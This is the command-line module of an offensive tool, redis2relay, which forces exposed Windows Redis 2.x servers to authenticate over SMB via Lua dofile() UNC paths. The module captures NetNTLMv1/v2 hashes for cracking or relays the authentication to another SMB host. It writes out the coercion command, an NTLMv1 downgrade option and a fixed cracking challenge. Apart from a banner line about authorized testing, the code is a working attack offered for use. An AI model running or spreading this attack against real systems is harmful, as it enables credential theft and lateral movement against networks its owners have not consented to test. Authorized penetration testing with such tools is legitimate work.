"""redis2relay CLI -- skelsec/impacket-style flag interface.

check | capture | listen | relay
"""
import argparse
import asyncio
import binascii
import json
import logging
import os
import sys
import time

from . import __version__
from . import smb, ntlm
from .redisclient import RedisClient

log = logging.getLogger("redis2relay")

BANNER = r"""
   ____                   ____               _    _
  |  _ \ ___ _ __  _   _ |  _ \ ___  _   _ | | _(_) ___
  | |_) / _ \ '_ \| | | || |_) / _ \| | | || |/ / |/ _ \
  |  _ <  __/ | | | |_| ||  _ < (_) | |_| ||   <| |  __/
  |_| \_\___|_| |_|\__, ||_| \_\___/ \__,_|_|\_\_|\___|
                   |___/  v%s   (authorized testing only)
""" % __version__

USAGE = """
  redis2relay check    -H 10.0.0.5 [-p 6379] [--json]
  redis2relay capture  -H 10.0.0.5 -l 192.168.1.10 [-c 1122334455667788] [-o out]
  redis2relay listen   -l 192.168.1.10 [-c 1122334455667788] [-o out]
  redis2relay relay    -H 10.0.0.5 -l 192.168.1.10 -r 10.0.0.6
"""

HELP_EPILOG = """
commands:
  check     fingerprint Redis (version/os/auth), flag the vulnerable profile
  capture   start SMB listeners, auto-fire coercion, dump NetNTLMv1/v2 hashes
            (v1 auto-split to hashcat -m 14000 CT lines + crack.sh line)
  listen    capture server only -- fire the coercion yourself:
              redis-cli -h <target> eval "dofile('//<listen-ip>/share')" 0
  relay     natively relay the coerced auth to an SMB target
            (signing-required targets reject relayed sessions by design)

examples:
  redis2relay check -H 10.0.0.5
  redis2relay capture -H 10.0.0.5 -l 192.168.1.10 -c 1122334455667788 -o out
  redis2relay capture -H 10.0.0.5 -l 192.168.1.10 --no-ess     # force NTLMv1
  redis2relay relay  -H 10.0.0.5 -l 192.168.1.10 -r 10.0.0.6

outputs (--outdir):
  hashes_netntlmv2.txt     hashcat -m 5600
  hashes_netntlmv1_5500.txt hashcat -m 5500
  14000.hash              hashcat -m 14000 DES known-plaintext -> NT hash

credits: evilmog/ntlmv1-multi (v1 DES split), elnerd/Get-NetNTLM,
Greenwolf/ntlm_theft (coercion family), Responder (SMB answer style)
"""


def build_parser():
    p = argparse.ArgumentParser(
        prog="redis2relay",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        usage=USAGE,
        description="Coerce & capture/relay NTLM from exposed Redis 2.x on "
                    "Windows (MSOpenTech builds) via Lua dofile() UNC paths.",
        epilog=HELP_EPILOG)
    p.add_argument("-V", "--version", action="version",
                   version="redis2relay %s" % __version__)
    sub = p.add_subparsers(dest="mode", metavar="command")

    # -- check --------------------------------------------------------------
    sp = sub.add_parser("check", help="fingerprint Redis",
                        description="Fingerprint a Redis instance and flag "
                                    "the vulnerable (unauth, Windows, <4.0) "
                                    "profile.")
    sp.add_argument("-H", "--host", required=True, metavar="RHOST",
                    help="Redis target IP")
    sp.add_argument("-p", "--port", type=int, default=6379, metavar="PORT",
                    help="Redis port (default: 6379)")
    sp.add_argument("--json", action="store_true", help="JSON output")

    # -- capture ------------------------------------------------------------
    sp = sub.add_parser(
        "capture", help="coerce + capture NTLM hashes",
        description="Start SMB listeners, fire the coercion and dump "
                    "NetNTLMv1/v2 in crackable formats.")
    sp.add_argument("-H", "--host", required=True, metavar="RHOST",
                    help="Redis target IP")
    sp.add_argument("-p", "--port", type=int, default=6379, metavar="PORT",
                    help="Redis port (default: 6379)")
    sp.add_argument("-l", "--listen-ip", required=True, metavar="IP",
                    help="interface IP victims connect back to")
    sp.add_argument("--ports", default="445,139", metavar="P,P",
                    help="SMB listener ports (default: 445,139 -- 139 "
                         "matters for legacy CRT/SFU redirector stacks)")
    sp.add_argument("-m", "--method", default="dofile",
                    choices=["dofile", "config-dir"],
                    help="coercion method (default: dofile)")
    sp.add_argument("-c", "--challenge", default=None, metavar="HEX16",
                    help="fixed 16-hex server challenge "
                         "(v1 DES tables: 1122334455667788)")
    sp.add_argument("-o", "--outdir", default=".", metavar="DIR",
                    help="output directory (default: .)")
    sp.add_argument("--no-ess", action="store_true",
                    help="drop ESS in the Type2 (steers legacy clients to "
                         "NTLMv1-style responses)")
    sp.add_argument("-d", "--domain", default=None, metavar="DOMAIN",
                    help="NetBIOS domain presented in the NTLM challenge "
                         "(default: WORKGROUP)")
    sp.add_argument("--hostname", default=None, metavar="NAME",
                    help="NetBIOS computer name presented in the challenge "
                         "(default: REDIS2RELAY)")
    sp.add_argument("-w", "--wait", type=int, default=120, metavar="SEC",
                    help="seconds to wait for a capture (default: 120)")
    sp.add_argument("--retrigger", type=int, default=30, metavar="SEC",
                    help="re-fire coercion every N seconds while waiting")

    # -- listen -------------------------------------------------------------
    sp = sub.add_parser(
        "listen", help="capture server only (manual coercion)",
        description="Run the SMB capture server; fire coercion yourself.")
    sp.add_argument("-l", "--listen-ip", required=True, metavar="IP",
                    help="interface IP victims connect back to")
    sp.add_argument("--ports", default="445,139", metavar="P,P",
                    help="SMB listener ports (default: 445,139)")
    sp.add_argument("-c", "--challenge", default=None, metavar="HEX16")
    sp.add_argument("-o", "--outdir", default=".", metavar="DIR")
    sp.add_argument("--no-ess", action="store_true")
    sp.add_argument("-d", "--domain", default=None, metavar="DOMAIN",
                    help="NetBIOS domain presented in the NTLM challenge "
                         "(default: WORKGROUP)")
    sp.add_argument("--hostname", default=None, metavar="NAME",
                    help="NetBIOS computer name presented in the challenge "
                         "(default: REDIS2RELAY)")

    # -- relay --------------------------------------------------------------
    sp = sub.add_parser(
        "relay", help="relay the coerced auth to an SMB target",
        description="Natively relay the victim's SMB2 auth to a target. "
                    "Signing-required targets reject relayed sessions by "
                    "design.")
    sp.add_argument("-H", "--host", required=True, metavar="RHOST",
                    help="Redis target IP (coercion victim)")
    sp.add_argument("-p", "--port", type=int, default=6379, metavar="PORT",
                    help="Redis port (default: 6379)")
    sp.add_argument("-l", "--listen-ip", required=True, metavar="IP",
                    help="interface IP victims connect back to")
    sp.add_argument("-r", "--relay-target", required=True, metavar="HOST",
                    help="SMB relay target ip[:port] (default port 445)")
    sp.add_argument("--ports", default="445,139", metavar="P,P",
                    help="SMB listener ports (default: 445,139)")
    sp.add_argument("-m", "--method", default="dofile",
                    choices=["dofile", "config-dir"])
    return p


async def cmd_check(args):
    rc = RedisClient(args.host, args.port)
    info = await rc.info_server()
    if info is None:
        log.error("no Redis at %s:%d (or auth required and INFO denied)",
                  args.host, args.port)
        sys.exit(1)
    d = dict(info)
    d["requires_auth"] = await rc.requires_auth()
    if args.json:
        print(json.dumps(d, indent=2))
    else:
        print("Redis      : %s:%d" % (args.host, args.port))
        for k in ("redis_version", "os", "redis_mode", "arch_bits",
                  "process_id", "run_id", "requires_auth"):
            if k in d:
                print("%-11s: %s" % (k, d[k]))
        win = "Windows" in d.get("os", "")
        old = int(str(d.get("redis_version", "0")).split(".")[0]) < 4
        if win and old and not d["requires_auth"]:
            print("[+] vulnerable profile: unauth Redis %s on Windows -- "
                  "dofile() coercion should work"
                  % d.get("redis_version"))
    return d


async def cmd_capture(args, listen_only=False):
    challenge = binascii.unhexlify(args.challenge) if args.challenge \
        else os.urandom(8)
    kwargs = {}
    if getattr(args, "domain", None):
        kwargs["domain"] = args.domain
    if getattr(args, "hostname", None):
        kwargs["server"] = args.hostname
    type2 = ntlm.spnego_negtokenresp(
        ntlm.build_type2(challenge,
                         no_ess=getattr(args, "no_ess", False), **kwargs))
    sink = smb.CaptureSink(challenge, outdir=args.outdir, type2=type2)
    ports = [int(x) for x in args.ports.split(",")]
    await smb.serve(args.listen_ip, ports,
                    lambda st, peer: lambda: smb.CaptureConnection(
                        st, sink).run(), None)
    if listen_only:
        print("[*] listen-only; coerce manually, e.g.")
        print("    redis-cli -h <target> eval \"dofile('//%s/share')\" 0"
              % args.listen_ip)
        await asyncio.Event().wait()

    rc = RedisClient(args.host, args.port)

    async def trigger():
        reply = await rc.coerce(args.method, args.listen_ip)
        log.info("coercion reply: %s", (reply or "").strip())
        if reply and "Invalid argument" in reply:
            log.warning("EINVAL: client refused the path (seen when a "
                        "competing SMB server answered badly); ensure no "
                        "other listener owns 445/139")

    await trigger()
    deadline = time.time() + args.wait
    n = 0
    while time.time() < deadline and not sink.captures:
        await asyncio.sleep(args.retrigger)
        n += 1
        if n * args.retrigger < args.wait:
            await trigger()
    print("[*] done. %d capture(s). hashes in %s"
          % (len(sink.captures), args.outdir))


async def cmd_relay(args):
    tgt = args.relay_target.removeprefix("smb://")
    host, _, port = tgt.partition(":")
    port = int(port or 445)

    def factory(stream, peer):
        async def run():
            tr, tw = await asyncio.open_connection(host, port)
            await smb.RelayConnection(stream, tr, tw).run()
        return run
    ports = [int(x) for x in args.ports.split(",")]
    await smb.serve(args.listen_ip, ports, factory, None)
    rc = RedisClient(args.host, args.port)
    reply = await rc.coerce(args.method, args.listen_ip)
    log.info("coercion reply: %s", (reply or "").strip())
    log.info("relaying live auth to %s:%d (Ctrl-C to stop)", host, port)
    await asyncio.Event().wait()


def main(argv=None):
    args = build_parser().parse_args(argv)
    lvl = logging.DEBUG if getattr(args, "debug", False) else logging.INFO
    logging.basicConfig(level=lvl,
                        format="%(asctime)s [%(levelname)s] %(message)s",
                        datefmt="%H:%M:%S")
    print(BANNER)
    if args.mode == "check":
        asyncio.run(cmd_check(args))
    elif args.mode == "capture":
        asyncio.run(cmd_capture(args))
    elif args.mode == "listen":
        asyncio.run(cmd_capture(args, listen_only=True))
    elif args.mode == "relay":
        asyncio.run(cmd_relay(args))
